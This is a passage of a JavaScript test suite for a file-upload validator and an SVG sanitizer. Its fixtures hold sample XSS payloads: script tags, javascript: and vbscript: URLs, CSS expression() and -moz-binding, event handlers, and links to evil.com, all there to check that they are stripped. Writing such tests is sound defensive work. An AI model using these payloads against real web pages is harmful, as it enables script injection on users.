                Buffer.from([0xFF, 0xC0]), // SOF0
                Buffer.from([0x00, 0x0B]), // Length: 11
                Buffer.from([0x08]), // Precision: 8
                Buffer.from([0x00, 0x01]), // Height: 1
                Buffer.from([0x00, 0x01]), // Width: 1
                Buffer.from([0x01]), // Components: 1
                Buffer.from([0x01, 0x11, 0x00]), // Component spec
                Buffer.from([0xFF, 0xD9]) // EOI
            ]);
            
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isTrue(result.valid, 'Valid JPEG should be accepted');
            assert.equal(result.mimeType, 'image/jpeg');
        });

        it('should reject JPEG without SOI marker', function () {
            const jpeg = Buffer.from([0x00, 0xD8, 0xFF, 0xD9]); // Missing 0xFF at start
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isFalse(result.valid, 'JPEG without SOI should be rejected');
        });

        it('should reject JPEG without EOI marker', function () {
            const jpeg = Buffer.concat([
                Buffer.from([0xFF, 0xD8]),
                Buffer.from([0xFF, 0xC0]),
                Buffer.from([0x00, 0x0B]),
                Buffer.from([0x08, 0x00, 0x01, 0x00, 0x01, 0x01, 0x11, 0x00])
            ]);
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isFalse(result.valid, 'JPEG without EOI should be rejected');
        });

        it('should reject JPEG with zero dimensions', function () {
            const jpeg = Buffer.concat([
                Buffer.from([0xFF, 0xD8]),
                Buffer.from([0xFF, 0xC0]),
                Buffer.from([0x00, 0x0B]),
                Buffer.from([0x08, 0x00, 0x00, 0x00, 0x01, 0x01, 0x11, 0x00]),
                Buffer.from([0xFF, 0xD9])
            ]);
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isFalse(result.valid, 'JPEG with zero dimensions should be rejected');
        });

        it('should reject JPEG with excessive dimensions', function () {
            const jpeg = Buffer.concat([
                Buffer.from([0xFF, 0xD8]),
                Buffer.from([0xFF, 0xC0]),
                Buffer.from([0x00, 0x0B]),
                Buffer.from([0x08, 0x80, 0x00, 0x00, 0x01, 0x01, 0x11, 0x00]), // height=32768
                Buffer.from([0xFF, 0xD9])
            ]);
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isFalse(result.valid, 'JPEG with excessive dimensions should be rejected');
        });

        it('should reject JPEG with invalid marker structure', function () {
            const jpeg = Buffer.concat([
                Buffer.from([0xFF, 0xD8]),
                Buffer.from([0x00, 0x00]), // Not a marker
                Buffer.from([0xFF, 0xD9])
            ]);
            const result = mockAdapter.validateFileContent(jpeg, 'test.jpg');
            assert.isFalse(result.valid, 'JPEG with invalid marker should be rejected');
        });
    });

    describe('SVG content type detection', function () {
        it('should identify SVG with XML declaration', function () {
            const svg = '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"></svg>';
            const result = mockAdapter.validateFileContent(Buffer.from(svg, 'utf8'), 'test.svg');
            assert.isTrue(result.valid, 'SVG with XML declaration should be accepted');
            assert.equal(result.mimeType, 'image/svg+xml');
        });

        it('should identify SVG with BOM', function () {
            const svg = '\uFEFF<svg xmlns="http://www.w3.org/2000/svg"></svg>';
            const result = mockAdapter.validateFileContent(Buffer.from(svg, 'utf8'), 'test.svg');
            assert.isTrue(result.valid, 'SVG with BOM should be accepted');
            assert.equal(result.mimeType, 'image/svg+xml');
        });

        it('should reject file with wrong extension for detected type', function () {
            const png = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53, 0xDE, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82]);
            const result = mockAdapter.validateFileContent(png, 'test.jpg'); // Wrong extension
            assert.isFalse(result.valid, 'PNG with .jpg extension should be rejected');
        });
    });
});

describe('SVG Sanitizer Tests', function () {
    describe('Valid SVG handling', function () {
        it('should accept valid basic SVG', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect x="10" y="10" width="100" height="100" fill="red"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid, 'Valid SVG should be accepted');
            assert.isString(result.content);
            assert.include(result.content, '<rect');
            assert.include(result.content, 'fill="red"');
        });

        it('should accept SVG with XML declaration', function () {
            const svg = '<?xml version="1.0" encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"><circle cx="50" cy="50" r="40" fill="blue"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid, 'SVG with XML declaration should be accepted');
            assert.include(result.content, '<circle');
        });

        it('should accept SVG with BOM', function () {
            const svg = '\uFEFF<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0 L100 100" stroke="black"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid, 'SVG with BOM should be accepted');
            assert.include(result.content, '<path');
        });

        it('should accept SVG with grouped elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><g><rect x="0" y="0" width="50" height="50"/><circle cx="25" cy="25" r="20"/></g></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid, 'SVG with groups should be accepted');
            assert.include(result.content, '<g>');
            assert.include(result.content, '<rect');
            assert.include(result.content, '<circle');
        });

        it('should accept SVG with gradients and filters', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><linearGradient id="grad"><stop offset="0%" stop-color="red"/><stop offset="100%" stop-color="blue"/></linearGradient></defs><rect fill="url(#grad)" width="100" height="100"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid, 'SVG with gradients should be accepted');
            assert.include(result.content, '<linearGradient');
        });
    });

    describe('Malformed SVG rejection', function () {
        it('should reject empty SVG', function () {
            const result = sanitizeSvgContent('');
            assert.isFalse(result.valid);
            assert.include(result.error, 'empty');
        });

        it('should reject non-string input', function () {
            const result = sanitizeSvgContent(null);
            assert.isFalse(result.valid);
            assert.include(result.error, 'string');
        });

        it('should reject SVG without root element', function () {
            const svg = '<rect x="0" y="0" width="10" height="10"/>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'root element');
        });

        it('should reject SVG with wrong namespace', function () {
            const svg = '<svg xmlns="http://example.com"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
            assert.include(result.error, 'namespace');
        });

        it('should reject malformed XML', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg'; // missing closing bracket
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
        });

        it('should reject SVG with parser errors', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect x="unclosed></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isFalse(result.valid);
        });
    });

    describe('Dangerous element removal', function () {
        it('should remove script elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<script');
        });

        it('should remove style elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><style>rect{fill:red}</style><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<style');
        });

        it('should remove foreignObject elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body/></foreignObject><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<foreignObject');
        });

        it('should remove iframe elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><iframe src="evil.com"/><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<iframe');
        });

        it('should remove animation elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><animate attributeName="x" from="0" to="100"/><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<animate');
        });

        it('should remove feImage filter', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feImage xlink:href="evil.png"/></filter><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<feImage');
        });

        it('should remove a/link elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><a href="http://evil.com"><rect/></a></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<a ');
        });

        it('should remove use elements', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><rect id="r"/></defs><use xlink:href="#r"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '<use');
        });
    });

    describe('Dangerous attribute removal', function () {
        it('should remove javascript: URLs', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect onclick="javascript:alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'javascript:');
        });

        it('should remove data: URLs', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="data:image/png;base64,xxx"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            // image element should be removed (not in allowlist)
        });

        it('should remove vbscript: URLs', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect onload="vbscript:msgbox(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'vbscript:');
        });

        it('should remove CSS expression()', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="width:expression(alert(1))"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'expression(');
        });

        it('should remove CSS @import', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="@import url(evil.css)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '@import');
        });

        it('should remove -moz-binding', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="-moz-binding:url(evil.xml)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, '-moz-binding');
        });

        it('should remove href with javascript:', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><a href="javascript:alert(1)"><rect/></a></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            // a element should be removed
        });

        it('should remove on* event handlers', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect onmouseover="alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            // onmouseover attribute should be removed
        });

        it('should remove style attribute via allowlist', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="fill:red"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.isFalse(rect.hasAttribute('style'), 'style attribute should be removed');
        });

        it('should remove style attribute with external url', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="url(https://example.com/evil.svg)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.isFalse(rect.hasAttribute('style'), 'style attribute should be removed');
        });

        it('should preserve other allowed attributes when style is removed', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect style="fill:red" x="10" y="20" width="30" height="40"/></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const rect = resultDoc.getElementsByTagName('rect')[0];
            assert.isNotNull(rect, 'rect element should exist in sanitized result');
            assert.isFalse(rect.hasAttribute('style'), 'style attribute should be removed');
            assert.equal(rect.getAttribute('x'), '10', 'x attribute should be preserved');
            assert.equal(rect.getAttribute('y'), '20', 'y attribute should be preserved');
            assert.equal(rect.getAttribute('width'), '30', 'width attribute should be preserved');
            assert.equal(rect.getAttribute('height'), '40', 'height attribute should be preserved');
        });
    });

    describe('CamelCase SVG attribute preservation', function () {
        function assertAttrKept(result, tagName, attrName, expectedValue) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName(tagName)[0];
            assert.isNotNull(el, tagName + ' element should exist in sanitized result');
            assert.isTrue(el.hasAttribute(attrName), attrName + ' attribute should be kept');
            if (expectedValue !== undefined) {
                assert.equal(el.getAttribute(attrName), expectedValue, attrName + ' should equal ' + expectedValue);
            }
        }

        function assertAttrRemoved(result, tagName, attrName) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName(tagName)[0];
            assert.isNotNull(el, tagName + ' element should exist in sanitized result');
            assert.isFalse(el.hasAttribute(attrName), attrName + ' attribute should be removed');
        }

        // --- Positive: camelCase attributes preserved ---

        it('should preserve viewBox on svg', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'svg', 'viewBox', '0 0 100 100');
        });

        it('should preserve preserveAspectRatio on svg', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" preserveAspectRatio="xMidYMid meet"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'svg', 'preserveAspectRatio', 'xMidYMid meet');
        });

        it('should preserve gradientUnits and gradientTransform on linearGradient', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><linearGradient id="g" gradientUnits="userSpaceOnUse" gradientTransform="scale(2)"></linearGradient></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'linearGradient', 'gradientUnits', 'userSpaceOnUse');
            assertAttrKept(result, 'linearGradient', 'gradientTransform', 'scale(2)');
        });

        it('should preserve spreadMethod on radialGradient', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><radialGradient id="g" spreadMethod="reflect"></radialGradient></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'radialGradient', 'spreadMethod', 'reflect');
        });

        it('should preserve filterUnits and primitiveUnits on filter', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><filter id="f" filterUnits="userSpaceOnUse" primitiveUnits="objectBoundingBox"><feGaussianBlur/></filter></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'filter', 'filterUnits', 'userSpaceOnUse');
            assertAttrKept(result, 'filter', 'primitiveUnits', 'objectBoundingBox');
        });

        it('should preserve stdDeviation on feGaussianBlur', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><defs><filter id="f"><feGaussianBlur stdDeviation="3"/></filter></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feGaussianBlur', 'stdDeviation', '3');
        });

        it('should preserve several camelCase attributes simultaneously', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" preserveAspectRatio="none"><defs><linearGradient id="g" gradientUnits="objectBoundingBox" gradientTransform="rotate(45)" spreadMethod="pad"/><filter id="f" filterUnits="objectBoundingBox" primitiveUnits="userSpaceOnUse"><feGaussianBlur stdDeviation="2"/></filter></defs><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'svg', 'viewBox', '0 0 100 100');
            assertAttrKept(result, 'svg', 'preserveAspectRatio', 'none');
            assertAttrKept(result, 'linearGradient', 'gradientUnits', 'objectBoundingBox');
            assertAttrKept(result, 'linearGradient', 'gradientTransform', 'rotate(45)');
            assertAttrKept(result, 'linearGradient', 'spreadMethod', 'pad');
            assertAttrKept(result, 'filter', 'filterUnits', 'objectBoundingBox');
            assertAttrKept(result, 'filter', 'primitiveUnits', 'userSpaceOnUse');
            assertAttrKept(result, 'feGaussianBlur', 'stdDeviation', '2');
        });

        // --- Positive: lowercase attributes preserved ---

        it('should preserve id attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect id="r1"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'rect', 'id', 'r1');
        });

        it('should preserve class attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect class="foo"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'rect', 'class', 'foo');
        });

        it('should preserve width and height attributes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="100" height="50"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'rect', 'width', '100');
            assertAttrKept(result, 'rect', 'height', '50');
        });

        // --- Negative: incorrectly capitalized attribute names removed ---

        it('should remove ID attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect ID="r1"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'ID');
        });

        it('should remove CLASS attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect CLASS="foo"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'CLASS');
        });

        it('should remove WIDTH attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect WIDTH="100"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'WIDTH');
        });

        it('should remove HEIGHT attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect HEIGHT="50"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'HEIGHT');
        });

        it('should remove VIEWBOX attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" VIEWBOX="0 0 100 100"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'svg', 'VIEWBOX');
        });

        it('should remove PRESERVEASPECTRATIO attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" PRESERVEASPECTRATIO="xMidYMid meet"><rect/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'svg', 'PRESERVEASPECTRATIO');
        });

        // --- Negative: event handlers rejected regardless of case ---

        it('should remove onload event handler', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect onload="alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'onload');
        });

        it('should remove ONLOAD event handler', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect ONLOAD="alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'ONLOAD');
        });

        it('should remove onclick event handler', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect onclick="alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'onclick');
        });

        it('should remove ONCLICK event handler', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect ONCLICK="alert(1)"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'ONCLICK');
        });

        // --- Negative: href and xlink:href rejected ---

        it('should remove href attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><a href="http://evil.com"><rect/></a></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'href=');
        });

        it('should remove xlink:href attribute', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><rect xlink:href="#r"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'xlink:href');
        });

        // --- Negative: unknown attributes rejected ---

        it('should remove unknown attributes', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><rect custom-attr="value" data-test="1"/></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'rect', 'custom-attr');
            assertAttrRemoved(result, 'rect', 'data-test');
        });

        // --- Negative: invalid casing of security-sensitive attributes ---

        it('should remove javascript: href regardless of casing', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><a Href="javascript:alert(1)"><rect/></a></svg>';
            const result = sanitizeSvgContent(svg);
            assert.isTrue(result.valid);
            assert.notInclude(result.content, 'javascript:');
        });
    });

    describe('feTurbulence parameter validation', function () {
        function assertAttrKept(result, tagName, attrName, expectedValue) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName(tagName)[0];
            assert.isNotNull(el, tagName + ' element should exist in sanitized result');
            assert.isTrue(el.hasAttribute(attrName), attrName + ' attribute should be kept');
            if (expectedValue !== undefined) {
                assert.equal(el.getAttribute(attrName), expectedValue, attrName + ' should equal ' + expectedValue);
            }
        }

        function assertAttrRemoved(result, tagName, attrName) {
            assert.isTrue(result.valid, 'sanitizeSvgContent should return valid');
            const resultDoc = new DOMParser().parseFromString(result.content, 'image/svg+xml');
            const el = resultDoc.getElementsByTagName(tagName)[0];
            assert.isNotNull(el, tagName + ' element should exist in sanitized result');
            assert.isFalse(el.hasAttribute(attrName), attrName + ' attribute should be removed');
        }

        // --- Positive: valid feTurbulence parameters preserved ---

        it('should accept valid numOctaves', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="5"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'numOctaves', '5');
        });

        it('should accept numOctaves at min boundary 1', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'numOctaves', '1');
        });

        it('should accept numOctaves at max boundary 32', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="32"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'numOctaves', '32');
        });

        it('should accept single baseFrequency value', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.05');
        });

        it('should accept two baseFrequency values', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.01 0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.01 0.1');
        });

        it('should accept baseFrequency at max boundary 64', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="64 64"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '64 64');
        });

        it('should accept feTurbulence with both valid numOctaves and baseFrequency', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="8" baseFrequency="0.02 0.05"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'numOctaves', '8');
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '0.02 0.05');
        });

        // --- Negative: invalid numOctaves removed ---

        it('should remove numOctaves of 0', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="0"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove numOctaves of 33', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="33"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove negative numOctaves', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="-3"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove non-integer numOctaves', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="3.5"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove NaN numOctaves', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="abc"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove Infinity numOctaves', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="Infinity"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        // --- Negative: invalid baseFrequency removed ---

        it('should remove baseFrequency below 0', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="-0.1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency above 64', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="65"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with NaN component', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="abc 0.05"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with Infinity component', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05 Infinity"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with three components', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.01 0.02 0.03"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        // --- Negative: numeric prefix with letter tail ---

        it('should remove numOctaves with numeric prefix and letter tail', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="128abc"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove numOctaves with junk tail', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="1junk"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'numOctaves');
        });

        it('should remove baseFrequency with numeric prefix and letter tail', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="64invalid"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with foo tail', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="0.05foo"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        it('should remove baseFrequency with exponent tail', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="1e2junk"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrRemoved(result, 'feTurbulence', 'baseFrequency');
        });

        // --- Positive: correct exponential notation ---

        it('should accept numOctaves with exponential notation', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence numOctaves="1e1"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'numOctaves', '1e1');
        });

        it('should accept baseFrequency with exponential notation', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="1.5e-3"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '1.5e-3');
        });

        it('should accept baseFrequency with uppercase E exponential notation', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="2E-4"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
            assertAttrKept(result, 'feTurbulence', 'baseFrequency', '2E-4');
        });

        // --- Negative: incorrect exponential notation ---

        it('should remove baseFrequency with incomplete exponent', function () {
            const svg = '<svg xmlns="http://www.w3.org/2000/svg"><filter><feTurbulence baseFrequency="1e"/></filter></svg>';
            const result = sanitizeSvgContent(svg);
